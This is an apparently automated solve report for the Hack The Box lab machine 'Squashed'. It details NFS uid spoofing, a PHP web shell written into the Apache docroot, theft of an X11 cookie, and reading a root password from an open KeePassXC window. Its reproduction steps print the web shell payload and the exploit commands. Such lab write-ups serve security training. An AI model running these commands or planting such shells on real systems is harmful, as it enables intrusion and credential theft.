# Squashed (HTB machine 514)

- **Difficulty** 36 (Easy), Linux
- **Started** 2026-11-26T19:21:28Z, IP `10.129.228.109`
- **ArTeX task** 63
- **User flag** `13340a188971ba88eeb8afe51437b55c` — accepted
- **Root flag** `df6068bd8114b6670da7b7f9057ef518` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 186 blobs referencing `10.129.228.109`.
- ArTeX task `63`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — World-writable NFS export of webroot + spoofable AUTH_SYS leads to unauthenticated PHP RCE as alex (finding #120, `network_misconfig_rce`)
  - **high** — Local root password exposed in plaintext KeePassXC session (X display :0) reachable with ross's NFS-readable .Xauthority -> root privilege escalation (finding #121, `credential-disclosure`)
  - **high** — The NFSv3 export /home/ross on 10.129.228.109 accepts a client-supplied AUTH_SYS credential, so an unauthenticated remote attacker can assert uid/gid 1001 … (finding #122, `NFS export trusts client-asserted AUTH_SYS uid (missing root_squash/all_squash on user identity) → unauthenticated disclosure of another user's 0700 home`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.109 — rpcbind 111/tcp, NFS 2049/tcp, mountd 43945/tcp; Apache/2.4.41 (Ubuntu) with PHP on 80/tcp. (finding #120)
- Export: /var/www/html (mode drwxr-xr-- alex www-data, owner uid 2017), write-capable for a client claiming uid 2017. (finding #120)
- Same root cause, second location: /home/ross is also exported to *; claiming uid 1001 (ross) allows reading ross's files — /home/ross/.Xauthority (57 bytes) was successfully read this way. (finding #120)
- Interface/parameter: NFSv3 MOUNT/CREATE/WRITE RPCs, and GET /<planted>.php?c=<command>. (finding #120)
- Note on naming: the export is not mode-0777 "world-writable"; it is writable by the file owner's uid (alex), and since AUTH_SYS uid is unauthenticated, that is effectively "anyone". (finding #120)
- Asset: 10.129.228.109 / squashed.htb — Ubuntu 20.04.5, kernel 5.4.0-131. (finding #121)
- Interfaces / parameters: (finding #121)
- NFS export /home/ross * (port 2049 / mountd): /home/ross/.Xauthority, uid 1001, mode 0600, 57 bytes. (finding #121)
- X11 display :0 (X.Org 1.20.13, started via lightdm/Xorg.wrap as root), MIT-MAGIC-COOKIE-1 auth. (finding #121)
- Local web shell http://10.129.228.109/sh.php executing as uid=2017(alex) (delivery vector covered by finding #120). (finding #121)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #120 (high, `network_misconfig_rce`) — World-writable NFS export of webroot + spoofable AUTH_SYS leads to unauthenticated PHP RCE as alex**
- **Attack path:** Host 10.129.228.109 exports /var/www/html (the Apache docroot) via NFSv3 to every host (*), and the NFS server trusts the client-asserted AUTH_SYS uid without any credential. Any unauthenticated attacker can therefore claim uid 2017 (alex), create a PHP file inside the docroot, and execute arbitrary OS commands as alex by requesting it over HTTP. Demonstrated live in this run: a fresh webshell was written over raw NFSv3 and used to read /home/alex/user.txt.
- **Reproduction / commands:** (1) Enumerate exports: nmap -Pn -sT -p111,2049 -sV --script nfs-showmount 10.129.228.109 → /home/ross * and /var/www/html *. (2) Create a payload locally: printf '<?php echo "PWNED63:"; system($_GET["c"]); ?>' > poc63.php (3) Write it into the docroot over raw NFSv3 with spoofed AUTH_SYS uid 2017 (no mount, no credentials): python3 nfs_poc63.py /var/www/html/poc63.php poc63.php → CREATE 0, WRITE 0, 45 bytes -> /var/www/html/poc63.php (If the MOUNT RPC returns status 13, bind the client … (4) Execute commands through Apache: curl -s --noproxy '*' "http://10.129.228.109/poc63.php?c=id" → PWNED63:uid=2017(alex) gid=2017(alex) groups=2017(alex)

**Finding #121 (high, `credential-disclosure`) — Local root password exposed in plaintext KeePassXC session (X display :0) reachable with ross's NFS-readable .Xauthority -> root privilege escalation**
- **Attack path:** On 10.129.228.109 (squashed.htb) the desktop user ross (uid 1001) keeps an unlocked KeePassXC 2.4.3 database open on X display :0, with "Hide passwords" disabled, so the entry Title System / Username root / Password <password omitted> is rendered in cleartext in the window. ross's X authentication cookie (~/.Xauthority, 57 bytes, 0600) is world-readable through the NFS export /home/ross, which trusts client-declared AUTH_SYS uids. Any local user — here alex (uid 2017) via the writable-docroot PHP webshell — can therefore attach to :0 with the stolen cookie, screenshot the open window, read the root password, and su root to a full root shell.
- **Reproduction / commands:** (1) Confirm the foothold identity: curl --noproxy '*' --get --data-urlencode "c=id" http://10.129.228.109/sh.php → PWNED:uid=2017(alex) gid=2017(alex) groups=2017(alex) (2) Read ross's X cookie over the NFS export /home/ross as AUTH_SYS uid 1001: (3) Place the copy where the web shell process (alex) can read it: base64 the 57 bytes and write them through sh.php to /var/www/html/.rxa (resulting mode 0644, uid 2017, 57 bytes — verified over NFS). (4) Attach to the display and enumerate windows: export XAUTHORITY=/var/www/html/.rxa DISPLAY=:0; xdpyinfo | head; xwininfo -root -tree | head → name of display: :0; window 0x1e00006 "Passwords - KeePassXC" (800x536+1+38).

**Finding #122 (high, `NFS export trusts client-asserted AUTH_SYS uid (missing root_squash/all_squash on user identity) → unauthenticated disclosure of another user's 0700 home`) — The NFSv3 export /home/ross on 10.129.228.109 accepts a client-supplied AUTH_SYS credential, so an unauthenticated remote attacker can assert uid/gid 1001 (=ross) and read ross's …**
- **Attack path:** The NFSv3 server on 10.129.228.109 exports /home/ross to * and authorises access purely on the client-asserted AUTH_SYS identity (uid/gid packed into the RPC credential, no all_squash). An unauthenticated attacker whose real identity is uid 10001 simply declares uid/gid 1001 and receives full read access to ross's 0700 home directory, including 0600 files such as .Xauthority (the X11 MIT-MAGIC-COOKIE), the KeePassXC profile and a KeePass database copy.
- **Reproduction / commands:** (1) Confirm the export list (no credentials needed): nmap -Pn -sT -p 2049 --script nfs-showmount 10.129.228.109 → /home/ross *, /var/www/html * (2) Place the PoC client (below) at nfsclient.py. It speaks raw ONC RPC: it asks rpcbind for mountd, MOUNTs the path, then issues NFSv3 LOOKUP/READDIR/READ with an AUTH_SYS credential built from the NFS_UID/NFS_GID environment variables. (3) Assert ross's identity and list the otherwise-private home: export NFS_UID=1001 NFS_GID=1001 (4) Read the 0600 X11 cookie (raw bytes to file): python3 nfsclient.py read /home/ross/.Xauthority > ross.Xauthority od -An -tx1 ross.Xauthority

### Privilege escalation

- **Finding #120 (high) — World-writable NFS export of webroot + spoofable AUTH_SYS leads to unauthenticated PHP RCE as alex:** Host 10.129.228.109 exports /var/www/html (the Apache docroot) via NFSv3 to every host (*), and the NFS server trusts the client-asserted AUTH_SYS uid without any credential. Any unauthenticated attacker can therefore claim uid 2017 (alex), create a PHP file inside the docroot, and execute arbitrary OS commands as alex by requesting it over HTTP. Demonstrated live in this run: a fresh webshell was written over raw NFSv3 and used to read /home/alex/user.txt.
- **Finding #121 (high) — Local root password exposed in plaintext KeePassXC session (X display :0) reachable with ross's NFS-readable .Xauthority -> root privilege escalation:** On 10.129.228.109 (squashed.htb) the desktop user ross (uid 1001) keeps an unlocked KeePassXC 2.4.3 database open on X display :0, with "Hide passwords" disabled, so the entry Title System / Username root / Password <password omitted> is rendered in cleartext in the window. ross's X authentication cookie (~/.Xauthority, 57 bytes, 0600) is world-readable through the NFS export /home/ross, which trusts client-declared AUTH_SYS uids. Any local user — here alex (uid 2017) via …
- **Finding #122 (high) — The NFSv3 export /home/ross on 10.129.228.109 accepts a client-supplied AUTH_SYS credential, so an unauthenticated remote attacker can assert uid/gid …:** The NFSv3 server on 10.129.228.109 exports /home/ross to * and authorises access purely on the client-asserted AUTH_SYS identity (uid/gid packed into the RPC credential, no all_squash). An unauthenticated attacker whose real identity is uid 10001 simply declares uid/gid 1001 and receives full read access to ross's 0700 home directory, including 0600 files such as .Xauthority (the X11 MIT-MAGIC-COOKIE), the KeePassXC profile and a KeePass database copy.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 514).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=63` has status `done`, completed `2026-11-26T19:35:19.264016+00:00`.
- Findings recorded for this task: 3 (finding IDs #120, #121, #122).
- Measured impact recorded in finding reports: #120: Exports enumerated: 2 of 2 (/var/www/html *, /home/ross *) are world-accessible, i.e. no host restriction on either (nfs-showmount). Write primitive: 3 of 3 docroot files created via spoofed AUTH_SYS in the recorded runs — probe2017.txt (9 bytes, HTTP 200), sh.php (44 bytes) … | #121: 1 of 1 recovered password worked for su root (no failed attempts), producing uid=0(root) gid=0(root) groups=0(root) and /root/root.txt = <hex omitted>. 1 of 1 X-display attach attempts with the NFS-copied .Xauthority succeeded (xdpyinfo on :0, X.Org 1.20.13); xwininfo -root …

### Source references

- Queue entry: `notes/queue.json` (id 514, slug `squashed-514`, state `solved`, retired `true`).
- Task record: `data/tasks/63/` (31 files; task name `HTB Squashed (10.129.228.109)`).
- Local ARTEX task DB findings: #120, #121, #122.
- Captured transcripts: `data/transcripts/conv-121.jsonl`, `data/transcripts/conv-122.jsonl`, `data/transcripts/conv-123.jsonl`, `data/transcripts/exp63-planner.jsonl`, `data/transcripts/exp63-worker-i809.jsonl`, `data/transcripts/exp63-worker-i814.jsonl`, `data/transcripts/exp63-worker-i815.jsonl`, `data/transcripts/exp63-worker-i816.jsonl`, `data/transcripts/exp63-worker-i823.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 186 blobs referencing `10.129.228.109`.
- Historical ARTEX run log: `.work/logs/box-514.log` (main checkout).
